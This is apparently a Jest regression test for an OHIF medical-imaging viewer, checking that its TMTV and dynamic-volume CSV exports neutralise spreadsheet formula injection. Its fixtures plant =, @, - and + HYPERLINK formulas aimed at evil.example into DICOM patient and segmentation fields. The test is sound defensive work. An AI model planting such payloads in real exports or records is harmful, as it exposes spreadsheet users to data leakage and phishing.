import dcmjs from 'dcmjs';
import { cache } from '@cornerstonejs/core';
import * as csTools from '@cornerstonejs/tools';
import { classes, DicomMetadataStore } from '@ohif/core';

jest.mock('@cornerstonejs/tools', () => {
  const actual = jest.requireActual('@cornerstonejs/tools');
  return {
    ...actual,
    utilities: {
      ...actual.utilities,
      segmentation: {
        ...actual.utilities.segmentation,
        getReferenceVolumeForSegmentation: jest.fn(),
      },
      dynamicVolume: {
        ...actual.utilities.dynamicVolume,
        getDataInTime: jest.fn(),
      },
    },
  };
});

import commandsModule from '../commandsModule';
import dynamicCommandsModule from '../../../cornerstone-dynamic-volume/src/commandsModule';

jest.mock(
  '@ohif/i18n',
  () => ({
    __esModule: true,
    default: { t: (value: string) => value },
  }),
  { virtual: true }
);

jest.mock(
  '@ohif/extension-cornerstone',
  () => ({
    getViewportFocalPoint: () => undefined,
  }),
  { virtual: true }
);

const { naturalizeDataset } = dcmjs.data.DicomMetaDictionary;
const metadataProvider = classes.MetadataProvider;

const FORMULA_PREFIX = /^[=+\-@\t\r]/;

const patientId = '=HYPERLINK("http://evil.example/a,b"&A1)';
const patientName = '@HYPERLINK("http://evil.example/name,x")';
const studyDate = '-HYPERLINK("http://evil.example/date,x")';
const segmentationLabel = '+HYPERLINK("http://evil.example/label,x")';

type Download = { csv: string; filename?: string };

function parseCsv(text: string): string[][] {
  const rows: string[][] = [];
  let row: string[] = [];
  let field = '';
  let inQuotes = false;

  for (let i = 0; i < text.length; i++) {
    const character = text[i];
    if (inQuotes) {
      if (character === '"') {
        if (text[i + 1] === '"') {
          field += '"';
          i++;
        } else {
          inQuotes = false;
        }
      } else {
        field += character;
      }
      continue;
    }
    if (character === '"') {
      inQuotes = true;
    } else if (character === ',') {
      row.push(field);
      field = '';
    } else if (character === '\n') {
      row.push(field);
      rows.push(row);
      row = [];
      field = '';
    } else if (character !== '\r') {
      field += character;
    }
  }

  if (field.length || row.length) {
    row.push(field);
    rows.push(row);
  }
  return rows;
}

function assertCellsNeutralized(csv: string, payloads: string[]) {
  const cells = parseCsv(csv).flat();
  for (const cell of cells) {
    expect(cell).not.toMatch(FORMULA_PREFIX);
  }
  for (const payload of payloads) {
    expect(cells.some(cell => cell.includes(payload))).toBe(true);
  }
}

function assertFilenameOmits(filename: string | undefined, payloads: string[]) {
  expect(filename).toEqual(expect.any(String));
  expect(filename).not.toMatch(FORMULA_PREFIX);
  for (const payload of payloads) {
    expect(filename).not.toContain(payload);
    expect(filename).not.toContain('evil.example');
  }
}

function installDownloadCapture(): { downloads: Download[]; restore: () => void } {
  const downloads: Download[] = [];
  const OriginalBlob = global.Blob;
  const originalCreate = document.createElement.bind(document);
  const originalClick = HTMLAnchorElement.prototype.click;
  const originalCreateObjectURL = URL.createObjectURL;
  const originalRevokeObjectURL = URL.revokeObjectURL;

  function CapturingBlob(parts: BlobPart[], options?: BlobPropertyBag) {
    const blob = new OriginalBlob(parts, options);
    if (String(options?.type || '').includes('csv')) {
      downloads.push({ csv: String(parts[0]) });
    }
    return blob;
  }
  CapturingBlob.prototype = OriginalBlob.prototype;
  global.Blob = CapturingBlob as unknown as typeof Blob;

  URL.createObjectURL = () => 'blob:captured';
  URL.revokeObjectURL = () => undefined;
  HTMLAnchorElement.prototype.click = () => undefined;

  document.createElement = ((tagName: string, options?: ElementCreationOptions) => {
    const element = originalCreate(tagName, options);
    if (tagName.toLowerCase() === 'a') {
      const realSetAttribute = element.setAttribute.bind(element);
      element.setAttribute = (name: string, value: string) => {
        if (name === 'download' && downloads.length) {
          downloads[downloads.length - 1].filename = value;
        }
        return realSetAttribute(name, value);
      };
    }
    return element;
  }) as typeof document.createElement;

  return {
    downloads,
    restore() {
      global.Blob = OriginalBlob;
      document.createElement = originalCreate;
      HTMLAnchorElement.prototype.click = originalClick;
      URL.createObjectURL = originalCreateObjectURL;
      URL.revokeObjectURL = originalRevokeObjectURL;
    },
  };
}

function dicomJson({
  studyUid,
  seriesUid,
  sopUid,
  numberOfFrames,
  temporalPositionIdentifier,
}: {
  studyUid: string;
  seriesUid: string;
  sopUid: string;
  numberOfFrames: string;
  temporalPositionIdentifier?: string;
}) {
  const dataset: Record<string, { vr: string; Value: unknown[] }> = {
    '00080016': { vr: 'UI', Value: ['1.2.840.10008.5.1.4.1.1.128'] },
    '00080018': { vr: 'UI', Value: [sopUid] },
    '00080020': { vr: 'DA', Value: [studyDate] },
    '00080060': { vr: 'CS', Value: ['PT'] },
    '00100010': { vr: 'PN', Value: [{ Alphabetic: patientName }] },
    '00100020': { vr: 'LO', Value: [patientId] },
    '0020000D': { vr: 'UI', Value: [studyUid] },
    '0020000E': { vr: 'UI', Value: [seriesUid] },
    '00280008': { vr: 'IS', Value: [numberOfFrames] },
  };
  if (temporalPositionIdentifier) {
    dataset['00200100'] = { vr: 'IS', Value: [temporalPositionIdentifier] };
  }
  return dataset;
}

function wadorsImageId(studyUid: string, seriesUid: string, sopUid: string) {
  return `wadors:https://archive.example/dicomweb/studies/${studyUid}/series/${seriesUid}/instances/${sopUid}/frames/1`;
}

function storeStudy(numberOfFrames: string, temporalPositionIdentifier?: string) {
  const studyUid = `1.2.826.0.1.3680043.10.${numberOfFrames}.${temporalPositionIdentifier || '0'}.${Date.now()}`;
  const seriesUid = `${studyUid}.1`;
  const sopUid = `${studyUid}.2`;
  const instance = naturalizeDataset(
    dicomJson({ studyUid, seriesUid, sopUid, numberOfFrames, temporalPositionIdentifier })
  );
  DicomMetadataStore.addInstances([instance]);
  const imageId = wadorsImageId(studyUid, seriesUid, sopUid);
  return { instance, imageId, studyUid, seriesUid, sopUid };
}

describe('TMTV CSV export formula injection', () => {
  let capture: ReturnType<typeof installDownloadCapture>;
  const getReferenceVolume = csTools.utilities.segmentation
    .getReferenceVolumeForSegmentation as jest.Mock;

  beforeEach(() => {
    capture = installDownloadCapture();
    getReferenceVolume.mockReturnValue({ imageIds: [] });
  });

  afterEach(() => {
    getReferenceVolume.mockReset();
    capture.restore();
  });

  async function exportReport(numberOfFrames: string) {
    const { imageId } = storeStudy(numberOfFrames);
    const stored = metadataProvider.get('instance', imageId);
    expect(stored.PatientID).toBe(patientId);
    expect(stored.StudyDate).toBe(studyDate);

    getReferenceVolume.mockReturnValue({ imageIds: [imageId] });

    let actions;
    const commandsManager = {
      runCommand(name, data) {
        return actions[name](data);
      },
    };
    const module = commandsModule({
      servicesManager: {
        services: {
          viewportGridService: {},
          uiNotificationService: {},
          displaySetService: {},
          hangingProtocolService: {},
          toolGroupService: {},
          cornerstoneViewportService: {},
          segmentationService: {},
        },
      },
      commandsManager,
      extensionManager: {
        getModuleEntry: () => ({ exports: { getEnabledElement: () => undefined } }),
      },
    });
    actions = module.actions;

    await actions.exportTMTVReportCSV({
      segmentations: [
        {
          segmentationId: 'seg-formula',
          label: segmentationLabel,
          representationData: { Labelmap: { volumeId: 'seg-volume' } },
          segments: {
            1: {
              cachedStats: {
                namedStats: {
                  lesionGlycolysis: { value: 12.5, unit: 'mL' },
                },
              },
            },
          },
        },
      ],
      tmtv: 4.2,
      config: {},
    });

    expect(capture.downloads).toHaveLength(1);
    return capture.downloads[0];
  }

  it('neutralizes formula characters from a single-frame PET study in the TMTV CSV and filename', async () => {
    const download = await exportReport('1');
    assertCellsNeutralized(download.csv, [patientId, patientName, studyDate, segmentationLabel]);
    assertFilenameOmits(download.filename, [patientId]);
  });

  it('neutralizes formula characters when the referenced PET image is a multiframe instance', async () => {
    const download = await exportReport('3');
    assertCellsNeutralized(download.csv, [patientId, patientName, studyDate, segmentationLabel]);
    assertFilenameOmits(download.filename, [patientId]);
  });
});

describe('dynamic volume CSV export formula injection', () => {
  let capture: ReturnType<typeof installDownloadCapture>;
  const getDataInTime = csTools.utilities.dynamicVolume.getDataInTime as jest.Mock;

  beforeEach(() => {
    capture = installDownloadCapture();
    getDataInTime.mockReturnValue([
      [[1, 2]],
      [[0, 0, 0]],
    ]);
  });

  afterEach(() => {
    cache._volumeCache.delete('display-set-formula');
    getDataInTime.mockReset();
    capture.restore();
  });

  it('neutralizes formula characters from the study in the time-data CSV and filename', () => {
    const { instance } = storeStudy('1', '1');
    expect(instance.PatientID).toBe(patientId);
    cache.putVolumeSync('display-set-formula', { numTimePoints: 2, imageIds: [] });

    const displaySet = {
      displaySetInstanceUID: 'display-set-formula',
      instances: [instance],
    };
    const module = dynamicCommandsModule({
      servicesManager: {
        services: {
          displaySetService: {
            getActiveDisplaySets: () => [displaySet],
            getDisplaySetCache: () => new Map(),
          },
          viewportGridService: { getState: () => ({ viewports: new Map() }) },
          segmentationService: {
            getLabelmapVolume: () => ({ volumeId: 'mask-1' }),
          },
        },
      },
      commandsManager: { runCommand: () => undefined },
    });

    module.actions.exportTimeReportCSV({
      segmentations: [{ segmentationId: 'seg-formula', label: segmentationLabel }],
      summaryStats: false,
    });

    expect(capture.downloads).toHaveLength(1);
    const download = capture.downloads[0];
    assertCellsNeutralized(download.csv, [patientId, studyDate, segmentationLabel]);
    assertFilenameOmits(download.filename, [patientId]);
  });
});
